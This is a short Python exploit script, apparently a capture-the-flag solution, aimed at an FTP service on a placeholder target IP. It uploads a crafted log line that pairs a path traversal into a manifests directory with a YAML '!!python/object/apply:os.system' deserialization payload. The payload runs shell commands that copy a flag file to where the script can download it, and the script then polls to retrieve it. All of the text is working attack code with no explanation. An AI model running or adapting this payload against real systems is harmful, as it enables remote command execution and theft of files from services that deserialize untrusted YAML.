import ftplib,io,time
T="<TARGET_IP>"; P=7319
def ftp(): 
    f=ftplib.FTP(); f.connect(T,P,timeout=8); f.login("anonymous","a@x"); return f
cmd='D=$(dirname $(find / -name "*.yml.build" -print -quit 2>/dev/null)); cp /opt/build/flag.txt $D/F2FLAG'
msg="!!python/object/apply:os.system ['%s']"%cmd
line='2026-12-25T00:00:00Z|../manifests/pwn3.yml|%s\n'%msg
f=ftp(); f.storbinary("STOR pwn3.log",io.BytesIO(line.encode())); f.quit()
for i in range(8):
    time.sleep(6)
    try:
        f=ftp(); b=io.BytesIO(); f.retrbinary("RETR processed/F2FLAG",b.write); f.quit()
        print("FLAG2 =>",b.getvalue().decode(errors="replace").strip()); break
    except Exception as e:
        try:f.quit()
        except:pass
        print("wait",i,str(e)[:40])
